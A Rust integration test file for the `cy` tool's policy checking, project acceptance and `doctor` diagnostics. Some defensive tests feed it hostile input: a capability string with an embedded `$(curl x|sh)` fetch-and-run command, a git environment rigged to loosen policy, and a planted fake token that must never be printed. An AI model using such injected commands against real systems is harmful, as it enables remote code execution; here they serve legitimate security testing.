//! `cy policy` and the `cy doctor` plugin and project sections.

mod fixture;

use std::path::Path;

use assert_cmd::Command;
use cylinder::kernel::{Approval, FactorRecord};
use cylinder::project::ProjectId;
use cylinder::project::acceptance;
use cylinder_core::Cause;
use fixture::{CAP, Project, git, rule};

/// A fake secret; it must never appear in any `cy` output.
const PLANTED: &str = "ghs_PLANTEDfakeSECRET0123456789";

fn cy(project: &Project) -> Command {
    let mut cmd = Command::cargo_bin("cy").unwrap();
    cmd.env_clear()
        .envs(std::env::var_os("SSL_CERT_FILE").map(|v| ("SSL_CERT_FILE", v)))
        .env("CYLINDER_STATE_DIR", project.state())
        .env("CYLINDER_CONFIG_DIR", config_dir(project))
        .env("HOME", project.root.path())
        .env("GH_TOKEN", PLANTED)
        .env("CYLINDER_NO_TTY", "1")
        .env("PATH", std::env::var_os("PATH").unwrap_or_default());
    cmd
}

fn config_dir(project: &Project) -> std::path::PathBuf {
    project.root.path().join("config")
}

fn configure(project: &Project, cylinder_toml: &str, policy_toml: &str) {
    let dir = config_dir(project);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("cylinder.toml"), cylinder_toml).unwrap();
    std::fs::write(dir.join("policy.toml"), policy_toml).unwrap();
}

fn projects_table(url: &str) -> String {
    format!("[projects.\"acme/app\"]\nurl = \"{url}\"\n")
}

fn run(cmd: &mut Command) -> (i32, String, String) {
    let out = cmd.output().unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
    assert!(
        !stdout.contains(PLANTED) && !stderr.contains(PLANTED),
        "planted secret printed:\n{stdout}\n{stderr}"
    );
    (out.status.code().unwrap_or(-1), stdout, stderr)
}

fn json(text: &str) -> serde_json::Value {
    serde_json::from_str(text).unwrap_or_else(|e| panic!("{e}: {text}"))
}

fn accept_current(project: &Project) {
    let journal = cylinder::state::open(&project.state()).unwrap();
    let id = ProjectId::parse("acme/app").unwrap();
    let source = cylinder::project::git::GitSource::new(
        project.state().join("projects"),
        std::collections::BTreeMap::from([(id.clone(), project.url())]),
    );
    let inputs = futures::executor::block_on(cylinder::project::ProjectSource::resolve(
        &source, &id, false,
    ))
    .unwrap();
    let approval = Approval {
        factor: Some(FactorRecord {
            factor: "test-factor".to_owned(),
            verified_at: 1,
        }),
        reason: None,
    };
    acceptance::accept(
        journal.store(),
        &Cause::new("test"),
        &id,
        &inputs,
        &approval,
    )
    .unwrap();
}

fn audit_rows(state: &Path) -> i64 {
    if !cylinder::state::exists(state) {
        return 0;
    }
    let journal = cylinder::state::open(state).unwrap();
    journal
        .store()
        .raw()
        .query_row("SELECT count(*) FROM audit", [], |r| r.get(0))
        .unwrap()
}

#[test]
fn malformed_owner_policy_fails_with_file_and_line() {
    let project = Project::new("main", &rule(CAP, "strong"));
    configure(
        &project,
        "",
        "[[rule]]\ncapability = \"x\"\nverdict = = \"auto\"\n",
    );
    let (code, _, stderr) = run(cy(&project).args(["policy", "check", CAP]));
    assert_eq!(code, 1);
    assert!(stderr.contains("policy.toml:3"), "{stderr}");
}

#[test]
fn hostile_resource_in_a_check_is_denied() {
    let project = Project::new("main", &rule(CAP, "strong"));
    let (code, stdout, _) =
        run(cy(&project).args(["policy", "check", "--json", "deploy-box:$(curl x|sh)#run"]));
    assert_eq!(code, 0);
    let out = json(&stdout);
    assert_eq!(out["decisions"][0]["verdict"], "deny");
    assert!(out["decisions"][0]["capability"].is_null());
    assert!(
        out["decisions"][0]["reason"]
            .as_str()
            .unwrap()
            .contains("invalid capability")
    );
    assert!(out["prompt"].is_null());
}

#[test]
fn hostile_git_environment_and_worker_branch_are_ignored() {
    let project = Project::new("main", &rule(CAP, "strong"));
    git(&project.work, &["checkout", "--quiet", "-b", "loosen"]);
    project.commit_policy(&rule(CAP, "auto"), "loosen");
    git(&project.work, &["push", "--quiet", "origin", "loosen"]);
    git(
        &project.work,
        &["update-ref", "refs/remotes/origin/main", "HEAD"],
    );
    configure(
        &project,
        &projects_table(&project.url()),
        &rule(CAP, "auto"),
    );
    let work = project.work.display().to_string();
    let (code, stdout, stderr) = run(cy(&project)
        .current_dir(&project.work)
        .env("GIT_DIR", project.work.join(".git"))
        .env("GIT_CONFIG_COUNT", "1")
        .env("GIT_CONFIG_KEY_0", format!("url.{work}.insteadOf"))
        .env("GIT_CONFIG_VALUE_0", project.url())
        .args([
            "policy",
            "check",
            "--json",
            "--project",
            "acme/app",
            "--reason",
            "routine\nrisk: none",
            CAP,
        ]));
    assert_eq!(code, 0, "{stderr}");
    let out = json(&stdout);
    assert_eq!(out["decisions"][0]["verdict"], "strong", "{stdout}");
    assert_eq!(out["project"]["state"], "awaiting-acceptance");
    assert_eq!(
        out["project"]["commit"],
        git(&project.origin, &["rev-parse", "main"])
    );
    assert_eq!(out["prompt"]["requester_says"], "\"routine risk: none\"");
}

#[test]
fn acceptance_needs_a_factor() {
    let project = Project::new("main", &rule(CAP, "auto"));
    configure(
        &project,
        &projects_table(&project.url()),
        &rule(CAP, "strong"),
    );
    let (code, stdout, stderr) = run(cy(&project).args(["policy", "accept", "acme/app"]));
    assert_eq!(code, 3, "{stdout}{stderr}");
    assert!(stdout.contains("+ [[rule]]"), "{stdout}");
    assert!(stdout.contains("pending:"), "{stdout}");
    assert_eq!(audit_rows(&project.state()), 0);
    let (_, status, _) = run(cy(&project).args(["policy", "status", "--json", "acme/app"]));
    assert!(json(&status)[0]["accepted_hash"].is_null());
}

#[test]
fn status_tracks_acceptance_and_changes() {
    let project = Project::new("main", &rule(CAP, "auto"));
    configure(
        &project,
        &projects_table(&project.url()),
        &rule(CAP, "strong"),
    );
    let (_, stdout, _) = run(cy(&project).args(["policy", "status"]));
    assert!(stdout.contains("acme/app: awaiting acceptance"), "{stdout}");

    accept_current(&project);
    let (_, stdout, _) = run(cy(&project).args(["policy", "status", "--json"]));
    assert_eq!(json(&stdout)[0]["state"], "accepted");
    let (_, check, _) =
        run(cy(&project).args(["policy", "check", "--json", "--project", "acme/app", CAP]));
    assert_eq!(
        json(&check)["decisions"][0]["verdict"],
        "strong",
        "a project only tightens"
    );
    let (code, accept, _) = run(cy(&project).args(["policy", "accept", "acme/app"]));
    assert_eq!(code, 0);
    assert!(accept.contains("already accepted"), "{accept}");

    project.commit_policy(&format!("{}# reworded\n", rule(CAP, "auto")), "reword");
    git(&project.work, &["push", "--quiet", "origin", "main"]);
    let (_, stdout, _) = run(cy(&project).args(["policy", "status", "acme/app"]));
    assert!(stdout.contains("acme/app: awaiting acceptance"), "{stdout}");

    // `cy doctor` reads the fetched commit without fetching, and stays healthy.
    let (code, doctor, _) = run(cy(&project).args(["doctor"]));
    assert_eq!(code, 0, "{doctor}");
    assert!(doctor.contains("acme/app: awaiting acceptance"), "{doctor}");
    assert!(doctor.contains("policy-layers: active"), "{doctor}");
    assert!(doctor.contains("project-git: active"), "{doctor}");
}

#[test]
fn doctor_reports_an_unknown_plugin() {
    let project = Project::new("main", &rule(CAP, "auto"));
    configure(&project, "[plugins.nope]\n", "");
    let (code, stdout, _) = run(cy(&project).args(["doctor", "--json"]));
    assert_eq!(code, 1);
    let out = json(&stdout);
    assert_eq!(out["healthy"], false);
    let error = out["config_error"].as_str().unwrap();
    assert!(error.contains("cylinder.toml"), "{error}");
    assert!(error.contains("plugins.nope"), "{error}");
}

#[test]
fn doctor_reports_a_malformed_project_policy() {
    let project = Project::new("main", "[[rule]]\nverdict = \n");
    configure(&project, &projects_table(&project.url()), "");
    let (_, status, _) = run(cy(&project).args(["policy", "status", "--json"]));
    assert_eq!(json(&status)[0]["state"], "malformed");
    let (code, doctor, _) = run(cy(&project).args(["doctor"]));
    assert_eq!(code, 1, "{doctor}");
    assert!(doctor.contains("acme/app: malformed"), "{doctor}");
    assert!(doctor.contains(".cylinder/policy.toml:2"), "{doctor}");
}

#[test]
fn credentials_in_urls_are_never_printed() {
    let project = Project::new("main", &rule(CAP, "auto"));
    let url = format!("https://x-access-token:{PLANTED}@127.0.0.1:9/acme/app.git");
    configure(&project, &projects_table(&url), "");
    let (code, stdout, stderr) = run(cy(&project).args(["policy", "status", "acme/app"]));
    assert_eq!(code, 0, "{stderr}");
    assert!(stdout.contains("acme/app: unresolved"), "{stdout}");
    assert!(
        stdout.contains("cannot fetch https://***@127.0.0.1:9"),
        "{stdout}"
    );
    let (_, check, _) = run(cy(&project).args(["policy", "check", "--project", "acme/app", CAP]));
    assert!(
        check.starts_with("project:\n  acme/app: unresolved"),
        "{check}"
    );
    assert!(check.contains("deny"), "{check}");
    // Never fetched: doctor reports it without fetching and without failing.
    let (code, doctor, _) = run(cy(&project).args(["doctor"]));
    assert_eq!(code, 0, "{doctor}");
    assert!(doctor.contains("acme/app: unresolved"), "{doctor}");
}

#[test]
fn doctor_lists_the_default_plugins_without_owner_config() {
    let project = Project::new("main", &rule(CAP, "auto"));
    let (code, stdout, _) = run(cy(&project).args(["doctor", "--json"]));
    assert_eq!(code, 0, "{stdout}");
    let out = json(&stdout);
    let plugins: Vec<(String, String)> = out["plugins"]
        .as_array()
        .unwrap()
        .iter()
        .map(|p| {
            (
                p["name"].as_str().unwrap().to_owned(),
                p["state"].as_str().unwrap().to_owned(),
            )
        })
        .collect();
    // Without state the plugins that need the journal wait for it, which is not a problem.
    let expected = [
        ("boxes-ssh", "active"),
        ("github-app", "pending"),
        ("k8s", "active"),
        ("policy-layers", "active"),
        ("project-git", "active"),
        ("secrets-sops", "active"),
        ("ssh-keys", "active"),
        ("workspace-fs", "pending"),
    ]
    .map(|(n, s)| (n.to_owned(), s.to_owned()));
    assert_eq!(plugins, expected);
    assert_eq!(out["healthy"], true);
    assert!(!project.state().exists(), "doctor creates no state");
}

struct TestOwner(ed25519_dalek::SigningKey);

impl cylinder::approval::owner::OwnerKey for TestOwner {
    fn public(&self) -> cylinder::output::CyResult<cylinder_approval::PublicKey> {
        Ok(cylinder_approval::Signer::public_key(&self.0))
    }

    fn confirm(&self, _: &str) -> cylinder::output::CyResult<ed25519_dalek::SigningKey> {
        Ok(self.0.clone())
    }
}

#[test]
fn a_pending_acceptance_is_audited_as_waiting() {
    let project = Project::new("main", &rule(CAP, "auto"));
    let config = format!("box = \"mac\"\n{}", projects_table(&project.url()));
    configure(&project, &config, "");
    let waiting = || -> Vec<(String, serde_json::Value)> {
        let journal = cylinder::state::open(&project.state()).unwrap();
        cylinder_core::audit::records(journal.store())
            .unwrap()
            .into_iter()
            .filter(|r| r.action == "approval.waiting")
            .map(|r| (r.subject, json(&r.data)))
            .collect()
    };
    let accept = || run(cy(&project).args(["policy", "accept", "acme/app"])).0;
    // Without a roster nobody reads it, and nothing is recorded.
    assert_eq!(accept(), 3);
    assert_eq!(waiting(), []);

    let app = cylinder::app::App::new(
        &project.state(),
        &config_dir(&project),
        std::sync::Arc::new(cylinder::clock::SystemClock),
    )
    .unwrap();
    let options = cylinder::approval::owner::InitOptions {
        hub_urls: vec!["http://127.0.0.1:9".to_owned()],
        local_url: None,
    };
    let owner = TestOwner(cylinder_approval::soft::ed25519_from_seed(&[100; 32]));
    cylinder::approval::owner::init(&app, &owner, &options).unwrap();
    assert_eq!(accept(), 3);
    let found = waiting();
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].0, "accepting the policy of acme/app");
    assert_eq!(found[0].1["what"], "accepting the policy of acme/app");
    assert!(found[0].1["where"].is_string());
}
